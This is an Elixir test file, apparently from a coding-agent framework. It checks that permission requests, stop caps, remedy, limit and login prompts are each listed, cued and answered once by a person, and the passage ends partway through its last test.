defmodule CodingAgentFramework.PromptsTest do
  @moduledoc """
  The inbox (F-179, `Prompt.tla`) over its real owners: an `Intake` that holds a permission
  request and a `Stop` at the cap, a `Mailbox` that keeps an ask, and a `Sessions` whose start
  waits on a startup dialog drawn by the screen stand-in, on a real tmux server and real dtach
  sockets. Each kind opens a prompt, is listed and cued, and is answered once; a delegate's
  parent is told once. The test hands `Prompts` each owner's cue, as `Cues` does in the tree.
  """
  use ExUnit.Case, async: true

  import CodingAgentFramework.TestHost

  alias CodingAgentFramework.{
    Accounts,
    Acts,
    AskingMains,
    Grants,
    Inlet,
    Intake,
    Limits,
    Logins,
    Mailbox,
    Mains,
    Prompts,
    Refusals
  }

  alias CodingAgentFramework.{Delegates, ScreenStandIn, Sessions, Tmux, Transcripts, Usage}
  alias CodingAgentFramework.{SessionsSetup, Stream, Watch}

  @subject_read_bound 1_000
  alias CodingAgentFramework.PromptsTest.{LoseAct, MuteMailbox, SlowSettle}

  @trust "Yes, I trust this folder"
  # The press bound a dialog's press waits (F-828); the tree gives the Inlet's.
  @press 60_000

  setup {SessionsSetup, :sessions}

  setup ctx do
    me = self()
    db = Path.join(ctx.dir, "caf.db")
    cue = &send(me, {:cue, &1})

    # A Stop the app's callback blocks is held for a person at once: the cap's last honored
    # block is the first.
    intake =
      start_supervised!(
        {Intake,
         db: db, host: "test", notify: cue, stop: fn _ -> {:block, "Go on."} end, stop_cap: 1}
      )

    tree = [
      %{name: "main", project: "app", parent: nil},
      %{name: "d1", project: "app", parent: "main"},
      %{name: "alpha", project: "app", parent: nil}
    ]

    grants = Grants.new(fn -> tree end, operator: "operator")

    mopts = [
      db: db,
      grants: grants,
      stream: ctx.stream,
      sessions_db: db,
      host: "test",
      notify: cue
    ]

    mailbox = start_supervised!({Mailbox, mopts})
    {:ok, mtable} = Mailbox.Table.open(db)

    inlet = start_supervised!({Inlet, tmux: ctx.server, see: scaled(2_000)})
    opts = Keyword.merge(ctx.opts, inlet: inlet, look: 50)
    spec = Supervisor.child_spec({Sessions, opts}, id: :dialogs, restart: :temporary)
    sessions = start_supervised!(spec)

    watch = start_supervised!({Watch, db: db, remedies: Watch.default_remedies(), notify: cue})
    acts = start_supervised!({Acts, db: db, start_id: "s1", host: "test", instance: "t"})
    popts = [host: "test", intake: intake, intake_db: db, sessions: sessions, sessions_db: db]
    popts = popts ++ [mailbox: mailbox, mailbox_db: db, watch: watch, watch_db: db]
    popts = popts ++ [acts: acts, acts_db: db, press: @press, notify: &send(me, {:prompts, &1})]
    prompts = start_supervised!({Prompts, popts})
    # `Prompts` reads once as it starts. A test acts only after that read, so no row it stores
    # is found by that read in place of the read the test cues (F-592).
    _ = :sys.get_state(prompts, scaled(5_000))

    {:ok,
     intake: intake,
     inlet: inlet,
     acts: acts,
     watch: watch,
     mailbox: mailbox,
     mtable: mtable,
     sessions: sessions,
     popts: popts,
     prompts: prompts}
  end

  # F-1069: news may wait 15 minutes, so a prompt that closes before its notice went in takes
  # the notice back.
  test "a prompt settled before its notice went in is never told", ctx do
    {id, row, holder} = asked_permission(ctx)
    assert {:ok, :sent} = Prompts.answer(ctx.prompts, id, "allow", "sam")
    Task.await(holder, scaled(5_000))
    _ = :sys.get_state(ctx.prompts, scaled(5_000))
    assert %{status: "undelivered"} = Mailbox.Table.get(ctx.mtable, row)
  end

  test "a notice already on its way stays when its prompt settles", ctx do
    {id, row, holder} = asked_permission(ctx)
    # As a waiter's mark leaves it, once no pass of `Mailbox` is left to run.
    _ = :sys.get_state(ctx.mailbox, scaled(5_000))
    now = System.os_time(:millisecond)
    Mailbox.Table.update(ctx.mtable, row, status: "sending", via: "waiter", sent_at: now)
    assert {:ok, :sent} = Prompts.answer(ctx.prompts, id, "allow", "sam")
    Task.await(holder, scaled(5_000))
    _ = :sys.get_state(ctx.prompts, scaled(5_000))
    assert %{status: "sending"} = Mailbox.Table.get(ctx.mtable, row)
  end

  test "a prompt that closed while the inbox was down takes its notice back", ctx do
    {id, row, holder} = asked_permission(ctx)
    :ok = stop_supervised(Prompts)
    # A parent's answer, which leaves no answer row of the inbox.
    assert {:ok, :sent} = Intake.answer(ctx.intake, int(id), :allow, by: "main")
    Task.await(holder, scaled(5_000))
    prompts = start_supervised!({Prompts, ctx.popts})
    _ = :sys.get_state(prompts, scaled(5_000))
    assert %{status: "undelivered"} = Mailbox.Table.get(ctx.mtable, row)
  end

  test "a prompt opened two days before a start is not read for its notice", ctx do
    {id, row, holder} = asked_permission(ctx)
    :ok = stop_supervised(Prompts)
    assert {:ok, :sent} = Intake.answer(ctx.intake, int(id), :allow, by: "main")
    Task.await(holder, scaled(5_000))
    later = fn -> System.os_time(:millisecond) + :timer.hours(48) end
    prompts = start_supervised!({Prompts, ctx.popts ++ [clock: later]})
    _ = :sys.get_state(prompts, scaled(5_000))
    assert %{status: "queued"} = Mailbox.Table.get(ctx.mtable, row)
  end

  test "a Mailbox that does not answer is asked once in a pass", ctx do
    sid = started(ctx, "d1")

    holds =
      for tool <- ["t1", "t2"] do
        fields = %{"tool_use_id" => tool, "tool_name" => "Bash", "tool_input" => %{}}
        holder = held(ctx, "PermissionRequest", sid, fields)
        [id] = cued(ctx)
        _ = :sys.get_state(ctx.prompts, scaled(5_000))
        {int(id), holder}
      end

    :ok = stop_supervised(Prompts)

    for {hold, holder} <- holds do
      assert {:ok, :sent} = Intake.answer(ctx.intake, hold, :allow, by: "main")
      Task.await(holder, scaled(5_000))
    end

    mute = start_supervised!({MuteMailbox, self()})
    popts = Keyword.put(ctx.popts, :mailbox, mute) ++ [again_after: :timer.hours(1)]
    prompts = start_supervised!({Prompts, popts})
    _ = :sys.get_state(prompts, scaled(5_000))
    assert_received {:take_back, "prompt:permission:" <> _}
    refute_received {:take_back, _}
  end

  defp asked_permission(ctx) do
    sid = started(ctx, "d1")
    input = %{"command" => "git push"}
    fields = %{"tool_use_id" => "t1", "tool_name" => "Bash", "tool_input" => input}
    holder = held(ctx, "PermissionRequest", sid, fields)
    [id] = cued(ctx)
    _ = :sys.get_state(ctx.prompts, scaled(5_000))
    assert [%{id: row}] = notices(ctx, "main")
    {id, row, holder}
  end

  # A hook's post held by `Intake`, as its plug holds it: the decision it gets back is written.
  defp held(ctx, event, sid, fields) do
    body = JSON.encode!(Map.merge(%{"hook_event_name" => event, "session_id" => sid}, fields))

    Task.async(fn ->
      {:ok, {:held, id, ref, wait}} = Intake.post(ctx.intake, "work", body)

      receive do
        {^ref, {:decision, decision}} ->
          Intake.written(ctx.intake, id, ref)
          {:decision, decision}

        {^ref, :release} ->
          :released
      after
        wait -> :timeout
      end
    end)
  end

  # The owners' cues, handed on as `Cues` would, until the inbox's cue that one of them makes:
  # a write that opens no prompt (a Stop's hold before the callback answers it) cues none.
  defp cued(ctx) do
    receive do
      {:cue, cue} ->
        Prompts.cue(ctx.prompts, cue)
        cued(ctx)

      {:prompts, %{topic: "prompts", ids: ids}} ->
        ids
    after
      scaled(5_000) -> flunk("no prompts cue")
    end
  end

  # Until answered prompt `id` has left the open list, the owners' cues handed on as `cued/1`
  # hands them. At every check it is open `answering` or on the page of closed ones, never in
  # neither (F-852). The open list is read first, so a prompt it no longer shows is closed.
  defp left_open(ctx, id) do
    {:ok, open} = Prompts.read(ctx.prompts)
    {:ok, %{prompts: closed}} = Prompts.answered(ctx.prompts)

    case Enum.find(open, &(&1.id == id)) do
      nil ->
        assert Enum.any?(closed, &(&1.id == id))

      %{status: "answering"} ->
        receive do
          {:cue, cue} ->
            Prompts.cue(ctx.prompts, cue)
            left_open(ctx, id)
        after
          scaled(5_000) -> flunk("no owner's cue while #{id} is answering")
        end
    end
  end

  defp notices(ctx, to),
    do: for(%{to_agent: ^to, kind: "prompt"} = m <- Mailbox.Table.open_rows(ctx.mtable), do: m)

  # A headless delegate of `main` started as `Delegates` starts one (F-152): its row names its
  # account's session, which the hooks name.
  defp started(ctx, name, brief \\ "Review it.") do
    {:ok, {:queued, _}} = Mailbox.brief(ctx.mailbox, "main", name, brief, Stream.uuid())

    {:ok, first} =
      Mailbox.launch(ctx.mailbox, name, System.os_time(:millisecond) + 60_000, via: :stream)

    launch =
      Keyword.put(
        SessionsSetup.headless(ctx, :on_message),
        :first,
        Map.take(first, [:uuid, :text])
      )

    answer = Sessions.start(ctx.sessions, name, ctx.account, launch)
    {:ok, _} = Mailbox.launched(ctx.mailbox, first.id, answer)
    {:ok, %{session_id: sid}} = answer
    flush_cues()
    sid
  end

  defp flush_cues do
    receive do
      {:cue, _} -> flush_cues()
    after
      0 -> :ok
    end
  end

  # F-1011: a prompt typed while a turn runs posts its `UserPromptSubmit` at once, with that turn's
  # `prompt_id`. The request held then still waits, and its answer reaches its hook.
  test "a permission request held while a prompt is queued stays open and is answered", ctx do
    sid = started(ctx, "d1")
    input = %{"command" => "git push"}
    turn = %{"prompt_id" => "p1"}
    fields = %{"tool_use_id" => "t1", "tool_name" => "Bash", "tool_input" => input}
    holder = held(ctx, "PermissionRequest", sid, Map.merge(fields, turn))
    [id] = cued(ctx)
    assert {:ok, [%{id: ^id, status: "open"} = card]} = Prompts.read(ctx.prompts)

    queued = %{
      "hook_event_name" => "UserPromptSubmit",
      "session_id" => sid,
      "prompt" => "And then?"
    }

    body = JSON.encode!(Map.merge(queued, turn))
    assert {:ok, posted} = Intake.post(ctx.intake, "work", body)
    refute match?({:held, _, _, _}, posted)
    Prompts.cue(ctx.prompts, %{topic: "intake"})

    assert {:ok, [^card]} = Prompts.read(ctx.prompts)
    assert Task.yield(holder, 0) == nil

    assert {:ok, :sent} = Prompts.answer(ctx.prompts, id, "allow", "sam")
    assert {:decision, decision} = Task.await(holder, scaled(5_000))

    assert %{"hookSpecificOutput" => %{"decision" => %{"behavior" => "allow"}}} =
             JSON.decode!(decision)
  end

  # Prompt.tla's Open, Answer and OneAnswer, and ParentToldOnce: a delegate's held permission
  # request is one prompt, its parent is told once across a restart of the inbox, and the
  # first answer is the only one.
  test "a delegate's permission request: listed, cued, its parent told once, answered once",
       ctx do
    sid = started(ctx, "d1")
    input = %{"command" => "git push"}
    fields = %{"tool_use_id" => "t1", "tool_name" => "Bash", "tool_input" => input}
    holder = held(ctx, "PermissionRequest", sid, fields)
    [id] = cued(ctx)

    assert {:ok, [p]} = Prompts.read(ctx.prompts)

    assert %{id: ^id, kind: "permission", status: "open", agent: "d1", parent: "main"} = p
    assert %{options: ["allow", "deny"], subagent: nil} = p
    assert p.text == asks("Bash", "command: git push")
    assert is_integer(p.opened_at) and p.deadline > p.opened_at

    # The filters: by agent, by subtree, by kind.
    assert {:ok, [^p]} = Prompts.read(ctx.prompts, subtree: "main")
    assert {:ok, [^p]} = Prompts.read(ctx.prompts, agent: "d1", kind: "permission")
    assert {:ok, []} = Prompts.read(ctx.prompts, subtree: "alpha")
    assert {:ok, []} = Prompts.read(ctx.prompts, kind: "ask")
    assert {:refused, {:bad, :filter}} = Prompts.read(ctx.prompts, kind: "other")

    # The parent is told once, from its delegate, under the prompt's id: again after a cue and
    # after the inbox's restart, nothing more.
    # F-1069: news, since a person is shown the request at once.
    assert [%{from_agent: "d1", text: text, mode: "now", wake: 2}] = notices(ctx, "main")
    asked = asks("Bash", "command: git push")
    assert text == "waiting on permission: #{asked} (prompt #{id})"
    Prompts.cue(ctx.prompts, %{topic: "mailbox"})
    :ok = stop_supervised(Prompts)
    prompts = start_supervised!({Prompts, ctx.popts})
    assert {:ok, [%{id: ^id}]} = Prompts.read(prompts)
    assert [_one] = notices(ctx, "main")

    # Its open is one row in `Acts` (F-202), the first read's, and a restart writes none again.
    key = "opened:test:#{id}"

    assert {:ok, [%{actor: "prompts:test", target: "d1", state: ^key, detail: detail}]} =
             Acts.rows(ctx.acts, act: "opened")

    assert %{"prompt" => ^id, "kind" => "permission", "agent" => "d1", "opened_at" => opened} =
             JSON.decode!(detail)

    assert opened == p.opened_at

    # A choice it does not offer, or no answerer, hands nothing on.
    assert {:refused, {:bad, :choice}} = Prompts.answer(prompts, id, "maybe", "sam")
    assert {:refused, {:bad, :who}} = Prompts.answer(prompts, id, "allow", "")
    assert {:refused, :no_prompt} = Prompts.answer(prompts, "permission:999", "allow", "sam")

    assert {:ok, :sent} = Prompts.answer(prompts, id, "allow", "sam")
    assert {:decision, decision} = Task.await(holder, scaled(5_000))

    assert %{"hookSpecificOutput" => %{"decision" => %{"behavior" => "allow"}}} =
             JSON.decode!(decision)

    assert [%{actor: "sam", hold: "answered"}] =
             Intake.Table.rows_by_id(Intake.Table.open(Path.join(ctx.dir, "caf.db")) |> elem(1), [
               int(id)
             ])

    # A second answer, and a late one, are refused: the first settled it.
    assert {:refused, :settled} = Prompts.answer(prompts, id, "deny", "sam")
    assert {:ok, []} = Prompts.read(prompts)

    # F-194: the one answer that went through is one row, settled by the owner's answer, with
    # who answered, the prompt, its choice and when it opened; no refused one is a row.
    assert {:ok, [row]} = Acts.rows(ctx.acts, act: "answer")
    assert %{actor: "sam", target: "d1", status: "settled", outcome: "verified"} = row

    assert %{"prompt" => ^id, "kind" => "permission", "choice" => "allow", "opened_at" => opened} =
             JSON.decode!(row.detail)

    assert opened == p.opened_at and row.claimed_at >= opened
  end

  defp int("permission:" <> n), do: String.to_integer(n)

  # The newest prompt, once `n` wait.
  defp nth(ctx, n) do
    {:ok, prompt} =
      await(fn ->
        {:ok, prompts} = Prompts.read(ctx.prompts)
        if length(prompts) == n, do: {:ok, Enum.max_by(prompts, & &1.opened_at)}, else: prompts
      end)

    prompt
  end

  defp asks(tool, input),
    do:
      "#{tool}. Its whole input, hidden characters written as their codes:\n\n```\n#{input}\n```"

  # F-189's new-2: a headless delegate's `can_use_tool` request, held in its `Stream` fold, is
  # a permission prompt as an interactive one's hook is: listed, its parent told once, answered
  # once through `Stream`, whose fold lets one answer in.
  test "a headless delegate's stream request is a permission prompt, answered once", ctx do
    popts = ctx.popts ++ [stream: ctx.stream, stream_db: Path.join(ctx.dir, "caf.db")]
    :ok = stop_supervised(Prompts)
    prompts = start_supervised!({Prompts, popts})
    ctx = %{ctx | prompts: prompts}

    sid = started(ctx, "d1", "ask to run it")

    SessionsSetup.stream_until(
      ctx,
      sid,
      &Enum.any?(&1.requests, fn {_, r} -> r.state == :held end)
    )

    Prompts.cue(prompts, %{topic: "stream:test"})
    [id] = cued(ctx)
    assert "permission:stream:" <> ^sid <> ":" <> request = id

    assert {:ok, [p]} = Prompts.read(prompts, kind: "permission")
    assert %{id: ^id, status: "open", agent: "d1", parent: "main", deadline: nil} = p
    assert %{options: ["allow", "deny"]} = p
    assert p.text =~ ~r/\ABash\. Its whole input, .*```\n.*command: true\n.*```\z/s
    assert is_integer(p.opened_at)

    assert [%{from_agent: "d1", text: "waiting on permission: Bash. " <> _ = told}] =
             notices(ctx, "main")

    assert told =~ p.text

    assert {:ok, %{uuid: ^request}} = Prompts.answer(prompts, id, {"deny", "Not now."}, "sam")
    assert {:refused, :settled} = Prompts.answer(prompts, id, "allow", "sam")
    SessionsSetup.stream_until(ctx, sid, &(&1.requests[request].state == :answered))
    assert {:ok, []} = Prompts.read(prompts, kind: "permission")
    assert {:refused, :settled} = Prompts.answer(prompts, id, "allow", "sam")
  end

  # Prompt.tla's cap prompt: the Stop hold at Claude Code's cap waits on a person, whose "go on"
  # is the last block it honors; the second answer is refused.
  test "a Stop held at the cap is a stop_cap prompt, answered once", ctx do
    sid = started(ctx, "d1")
    holder = held(ctx, "Stop", sid, %{"stop_hook_active" => false})
    [id] = cued(ctx)

    assert {:ok, [%{kind: "stop_cap", id: ^id, agent: "d1", options: ["go_on", "end"]}]} =
             Prompts.read(ctx.prompts)

    assert {:ok, :sent} = Prompts.answer(ctx.prompts, id, "go_on", "sam")
    assert {:decision, block} = Task.await(holder, scaled(5_000))
    assert %{"decision" => "block", "reason" => "Go on."} = JSON.decode!(block)
    assert {:refused, :settled} = Prompts.answer(ctx.prompts, id, "end", "sam")
  end

  # Heal.tla's Ask and Answer (F-182): a symptom the healer left to a person is a remedy prompt,
  # answered once; its approve puts the kind's remedy back on the allow-list.
  test "a remedy prompt is the Watch's asked symptom, answered once", ctx do
    started(ctx, "d1")
    sym = %{kind: "lost_viewer", target: "d1", state: "k1", source: "healer", since: 1}
    {:ok, %{id: sid}} = Watch.record(ctx.watch, sym)
    {:ok, false} = Watch.remedies(ctx.watch, {:drop, "lost_viewer", :not_viewed})
    {:ok, ^sid} = Watch.ask(ctx.watch, sym, :not_on_list)
    id = "remedy:#{sid}"
    assert cued(ctx) == [id]

    assert {:ok, [%{id: ^id, agent: "d1", parent: "main", options: ["approve", "leave"]} = p]} =
             Prompts.read(ctx.prompts, kind: "remedy")

    # F-590: the text is for a person, and the raw symptom stays a field a tool matches on.
    assert p.text ==
             "d1's viewer is gone. Its remedy, reopening its viewer, is off the allowed list, " <>
               "so the healer does not take it alone."

    raw = %{kind: "lost_viewer", target: "d1", reason: "not_on_list", remedy: "reopen"}
    assert p.symptom == raw
    # The Watch's prompt about a delegate is not the delegate's own wait: no notice.
    assert notices(ctx, "main") == []

    assert {:refused, {:bad, :choice}} = Prompts.answer(ctx.prompts, id, "act", "sam")
    assert {:ok, :answered} = Prompts.answer(ctx.prompts, id, "approve", "sam")
    assert {:refused, :settled} = Prompts.answer(ctx.prompts, id, "leave", "sam")
    assert {:ok, %{"lost_viewer" => %{allowed: true}}} = Watch.remedies(ctx.watch, :list)
    assert {:refused, :no_prompt} = Prompts.answer(ctx.prompts, "remedy:999", "leave", "sam")
    # Its answer's cue, once its row settled (F-295), is read.
    quiet(ctx)
    # Closed, it keeps its text and its raw symptom, from its `opened` fact.
    assert {:ok, %{prompts: [%{id: ^id, symptom: ^raw, text: text}]}} =
             Prompts.answered(ctx.prompts, agent: "d1")

    assert text == p.text

    # Asked for its bound (F-189's new-7): the act once, or leave; approve widens nothing there.
    capped = %{sym | state: "k2"}
    {:ok, %{id: cid}} = Watch.record(ctx.watch, capped)
    {:ok, ^cid} = Watch.ask(ctx.watch, capped, {:cap, 10, 3_600_000})
    id = "remedy:#{cid}"
    # The read that opens it may also be the first's close.
    assert id in cued(ctx)

    assert {:ok, [%{id: ^id, options: ["act", "leave"]}]} =
             Prompts.read(ctx.prompts, kind: "remedy")

    assert {:refused, {:bad, :choice}} = Prompts.answer(ctx.prompts, id, "approve", "sam")
    assert {:ok, :answered} = Prompts.answer(ctx.prompts, id, "act", "sam")
    assert {:ok, [%{answer: "act", answered_by: "sam"}]} = Watch.read(ctx.watch, state: "k2")

    # F-196: answered `act`, it shows `answering` while the act is the healer's to take and while
    # it runs, and leaves once the act's row has ended; its outcome is that row, a fault here.
    assert {:ok, [%{id: ^id, status: "answering", text: text, symptom: symptom}]} =
             Prompts.read(ctx.prompts, kind: "remedy")

    assert text ==
             "d1's viewer is gone. sam chose to act once: the healer takes it at its next check."

    assert symptom.reason == ~s(["cap",10,3600000])
    assert {:refused, :settled} = Prompts.answer(ctx.prompts, id, "leave", "sam")
    # Another act of the target, or another person's, is not this one.
    {:ok, _} = Acts.claim(ctx.acts, "sam", "d1", "k1", :reopen, detail: %{symptom: "k1"})
    {:ok, act} = Acts.claim(ctx.acts, "sam", "d1", "k2", :reopen, detail: %{symptom: "k2"})

    assert {:ok, [%{id: ^id, status: "answering", text: text}]} =
             Prompts.read(ctx.prompts, kind: "remedy")

    assert text =~ "sam chose to act once: reopening its viewer is under way."
    {:ok, :failed} = Acts.settle(ctx.acts, act, :failed, reason: :no_pane)
    assert {:ok, []} = Prompts.read(ctx.prompts, kind: "remedy")
    assert {:ok, [%{id: ^act, outcome: "failed"}]} = Acts.faults(ctx.acts)

    # F-203: a state that passes before its act leaves with it, passed before its act; one whose
    # act is under way stays until that act ends.
    acts =
      for state <- ["k3", "k4"] do
        {:ok, %{id: n}} = Watch.record(ctx.watch, %{sym | state: state})
        {:ok, ^n} = Watch.ask(ctx.watch, %{sym | state: state}, {:cap, 10, 3_600_000})
        {:ok, :answered} = Prompts.answer(ctx.prompts, "remedy:#{n}", "act", "sam")
        "remedy:#{n}"
      end

    {:ok, k4} = Acts.claim(ctx.acts, "sam", "d1", "k4", :reopen, detail: %{symptom: "k4"})
    assert {:ok, [_, _]} = Prompts.read(ctx.prompts, kind: "remedy")

    {:ok, [_, _, _]} =
      Watch.pass(ctx.watch, {"healer", "lost_viewer"}, %{targets: [], states: []})

    assert {:ok, [%{id: id}]} = Prompts.read(ctx.prompts, kind: "remedy")
    assert id == List.last(acts)
    {:ok, :recovered} = Acts.settle(ctx.acts, k4, :recovered)
    assert {:ok, []} = Prompts.read(ctx.prompts, kind: "remedy")
  end

  # Limit.tla's StartRefusedAtLimit and AnswerLeave (F-196): a start that every usable account
  # refuses at a limit is its owner's row, a limit prompt with the row's deadline, its parent's,
  # answered once through `Delegates`.
  test "a start waiting at a usage limit is a limit prompt, its owner's row, answered once",
       ctx do
    db = Path.join(ctx.dir, "caf.db")
    {:ok, accounts} = Accounts.new(Path.join(ctx.dir, "home"), ["work"])
    usage = start_supervised!({Usage, accounts: accounts, host: "test", db: db})
    resets = div(System.os_time(:millisecond), 1000) + 3_600
    limit = %{"status" => "rejected", "resetsAt" => resets, "rateLimitType" => "five_hour"}
    fact = %{at: System.os_time(:millisecond), evidence: %{"source" => "test"}, limit: limit}
    {:ok, _} = Usage.take(usage, "work", fact)

    transcripts =
      {Transcripts, programs: programs(), accounts: ["work"], db: db, interval: 3_600_000}

    project = %{
      name: "app",
      repo: ctx.dir,
      trunk: "main",
      remote: nil,
      setup: [],
      setup_timeout: scaled(1_000)
    }

    project = Map.merge(project, %{env: %{}, branches: ~r/\Aunit\//, cap: 1})

    dopts = [host: "test", db: db, sessions_db: db, sessions: ctx.sessions, stream: ctx.stream]
    dopts = [{:press, ctx.press} | dopts]
    dopts = dopts ++ [usage: usage, accounts: accounts, mailbox: ctx.mailbox, launch: []]
    dopts = dopts ++ [transcripts: start_supervised!(transcripts), projects: %{"app" => project}]
    kept = start_supervised!({Agent, fn -> [] end}, id: :kept)
    dopts = dopts ++ [kept: fn -> {:ok, Agent.get(kept, & &1)} end]
    delegates = start_supervised!({Delegates, dopts})
    popts = ctx.popts ++ [delegates: delegates, delegates_db: db]
    prompts = start_supervised!(Supervisor.child_spec({Prompts, popts}, id: :starts))

    assert {:ok, %{id: row, waiting: until}} =
             Delegates.start_delegate(delegates, "main", "app", "unit/one", "opus", "Go.")

    id = "limit:start:delegate:#{row}"
    assert {:ok, [p]} = Prompts.read(prompts, kind: "limit")
    assert %{id: ^id, agent: "app-unit-one", parent: "main", project: "app", status: "open"} = p
    assert p.options == ["wait", "leave"] and p.deadline == until + 120_000
    assert p.text =~ "delegate app-unit-one waits to start until a usage limit's reset"
    # It has no agent row yet: its parent places it in the subtree.
    assert {:ok, [%{id: ^id}]} = Prompts.read(prompts, subtree: "main")

    assert {:refused, {:bad, :choice}} = Prompts.answer(prompts, id, "go_on", "sam")

    # F-569 (`DelegateClaim.tla`'s OneInFlight): the leave claims the state the parent's `end`
    # claims, so while that end is held in its act the leave is refused; the end then refused
    # frees the state, and the leave takes it.
    test = self()

    held = fn _state ->
      send(test, {:ending, self()})
      receive do: (:refuse -> {:refused, :held})
    end

    by = %{
      state: fn -> Delegates.fix_state(delegates, "main", "app-unit-one") end,
      check: &Delegates.fix_check(:end, &1),
      fix: held
    }

    ending = Task.async(fn -> Acts.fix(ctx.acts, "main", "app-unit-one", "end", by) end)
    assert_receive {:ending, holder}, scaled(5_000)
    assert {:refused, {:claimed, "main"}} = Prompts.answer(prompts, id, "leave", "sam")
    send(holder, :refuse)
    assert {:refused, :held} = Task.await(ending, scaled(5_000))

    assert {:ok, :left} = Prompts.answer(prompts, id, "leave", "sam")
    assert {:refused, :settled} = Prompts.answer(prompts, id, "wait", "sam")
    assert {:ok, []} = Prompts.read(prompts, kind: "limit")

    # The refused answer's row, then the leave's answer row and the claim it took.
    assert {:ok, [refused, answer, leave]} = Acts.rows(ctx.acts, actor: "sam")
    assert %{act: "answer", outcome: "failed", reason: ~s(["claimed","main"])} = refused
    assert %{act: "leave", target: "app-unit-one", outcome: "verified"} = leave
    assert %{act: "answer", target: "app-unit-one", outcome: "verified"} = answer

    # F-1074: a start kept off the mains' accounts is one too, with that reason and no default.
    Agent.update(kept, fn _ -> ["work"] end)

    assert {:ok, %{waiting: nil}} =
             Delegates.start_delegate(delegates, "main", "app", "unit/two", "opus", "Go.")

    assert {:ok, [%{deadline: nil, text: text}]} = Prompts.read(prompts, kind: "limit")
    assert text =~ "app-unit-two waits to start: the main sessions' accounts are kept for them"
  end

  # Move.tla's Asked (F-1093): a main's resume whose own account is refused is one prompt, on a
  # real `Mains`, whose yes names the account, and which only an answer or the main acts on.
  test "a resume that would leave its account is a prompt: a yes, a wait, and no room", ctx do
    db = Path.join(ctx.dir, "caf.db")
    out = %{"work" => {:refused, {:login, :logged_out}}}
    logins = start_supervised!({Agent, fn -> out end}, id: :asked_logins)
    said = fn account, answer -> Agent.update(logins, &Map.put(&1, account, answer)) end
    mains = AskingMains.start!(ctx.dir, db, &Agent.get(logins, fn l -> Map.get(l, &1, :ok) end))
    {:ok, table} = Sessions.Table.open(db)
    popts = ctx.popts ++ [mains: mains, mains_db: db]
    prompts = start_supervised!(Supervisor.child_spec({Prompts, popts}, id: :questions))
    read = fn -> elem(Prompts.read(prompts, kind: "limit"), 1) end

    asked = fn name ->
      row = %{host: "test", name: name, socket: name, account: "work", cwd: ctx.dir}
      agent = Sessions.Table.starting(table, Map.merge(row, %{role: "parent", resume: nil}))
      fields = [status: "stopped", reason: "exited", session_id: "s-" <> name, project: "app"]
      Sessions.Table.update(table, agent, fields)
      assert {:ok, %{id: row, asked: "spare"}} = Mains.resume_main(mains, name)
      {agent, row}
    end

    {agent, row} = asked.("app-epic")
    assert [%{id: id, agent: "app-epic", project: "app", status: "open"} = p] = read.()
    assert String.starts_with?(id, "limit:start:main:#{row}:spare:")
    assert p.options == ["resume", "wait"] and p.deadline == nil
    assert p.text =~ "resume app-epic on account spare? work is not logged in; resume copies"
    assert p.text =~ "wait leaves it stopped until work can run it; unanswered, it waits"
    assert {:refused, {:bad, :choice}} = Prompts.answer(prompts, id, "leave", "sam")

    # No room at the yes: the prompt stays, the same one, and says why.
    said.("spare", {:refused, {:login, :logged_out}})
    assert {:refused, {:no_room, "spare", _}} = Prompts.answer(prompts, id, "resume", "sam")
    assert [%{id: ^id, text: text}] = read.()
    assert text =~ "The last yes was not followed: spare is not logged in"

    # While a limit prompt of the main's own asks about a move, this one is not shown beside it.
    until = div(System.os_time(:millisecond), 1000) + 3_600
    limit = %{"until" => until, "step" => "prompt", "move_to" => "spare"}
    Sessions.Table.update(table, agent, usage_limit: JSON.encode!(limit))
    assert [%{id: "limit:app-epic:" <> _}] = read.()
    Sessions.Table.update(table, agent, usage_limit: nil)
    assert [%{id: ^id}] = read.()

    said.("spare", :ok)
    assert {:ok, :resuming} = Prompts.answer(prompts, id, "resume", "sam")
    assert {:refused, :settled} = Prompts.answer(prompts, id, "resume", "sam")
    assert read.() == []

    asked.("app-api")
    assert [%{id: id}] = read.()
    assert {:ok, :waiting} = Prompts.answer(prompts, id, "wait", "sam")
    assert read.() == []
    assert {:refused, :settled} = Prompts.answer(prompts, id, "resume", "sam")
  end

  # F-181: an account whose login a check refused is a login prompt, with no agent, until a
  # check finds it logged in; its answer `check` is that check. F-205: its id names the refusal
  # (`login:<account>:<the refused check's time>`), so the same account refused again after a
  # login is a new prompt with a new id, and the old id stays settled.
  test "a refused login is a login prompt until a check finds it logged in; refused again, a new one",
       ctx do
    me = self()
    db = Path.join(ctx.dir, "caf.db")
    {:ok, accounts} = Accounts.new(Path.join(ctx.dir, "home"), ["work"])
    out = ~s({"loggedIn": false, "authMethod": "none"})
    logged_in = {:ok, %{status: 0, output: ~s({"loggedIn": true})}}

    said =
      start_supervised!(
        Supervisor.child_spec({Agent, fn -> {:ok, %{status: 1, output: out}} end}, id: :said)
      )

    # Each check reads the clock once: every refusal has a time of its own.
    ticks = start_supervised!(Supervisor.child_spec({Agent, fn -> 1_000 end}, id: :ticks))

    logins =
      start_supervised!(
        {Logins,
         accounts: accounts,
         host: "test",
         db: db,
         run: fn _ -> Agent.get(said, & &1) end,
         clock: fn -> Agent.get_and_update(ticks, &{&1, &1 + 1_000}) end,
         notify: &send(me, {:cue, &1})}
      )

    :ok = stop_supervised(Prompts)
    prompts = start_supervised!({Prompts, ctx.popts ++ [logins: logins, logins_db: db]})
    ctx = %{ctx | prompts: prompts}
    assert Logins.check(logins, "work") == {:refused, {:login, :logged_out}}
    assert cued(ctx) == ["login:work:1000"]

    assert {:ok, [%{id: "login:work:1000", kind: "login", agent: nil, options: ["check"]} = p]} =
             Prompts.read(prompts, kind: "login")

    assert p.text =~ "account work is not logged in (logged_out)"
    assert p.opened_at == 1_000

    # Still logged out: the check answers so, and the prompt stays, with the same id: a refusal
    # that is kept is the same prompt.
    assert {:refused, {:login, :logged_out}} =
             Prompts.answer(prompts, "login:work:1000", "check", "sam")

    assert {:ok, [%{id: "login:work:1000"}]} = Prompts.read(prompts, kind: "login")

    assert {:refused, {:bad, :choice}} =
             Prompts.answer(prompts, "login:work:1000", "go", "sam")

    # The id before the time is no prompt: the id is the refusal's.
    assert {:refused, :no_prompt} = Prompts.answer(prompts, "login:work", "check", "sam")

    Agent.update(said, fn _ -> logged_in end)
    assert {:ok, :logged_in} = Prompts.answer(prompts, "login:work:1000", "check", "sam")
    assert cued(ctx) == ["login:work:1000"]
    assert {:ok, []} = Prompts.read(prompts, kind: "login")
    assert {:refused, :settled} = Prompts.answer(prompts, "login:work:1000", "check", "sam")

    # Refused again: a new prompt, a new id, its own time. The first id stays settled, though
    # the account's row is refused again.
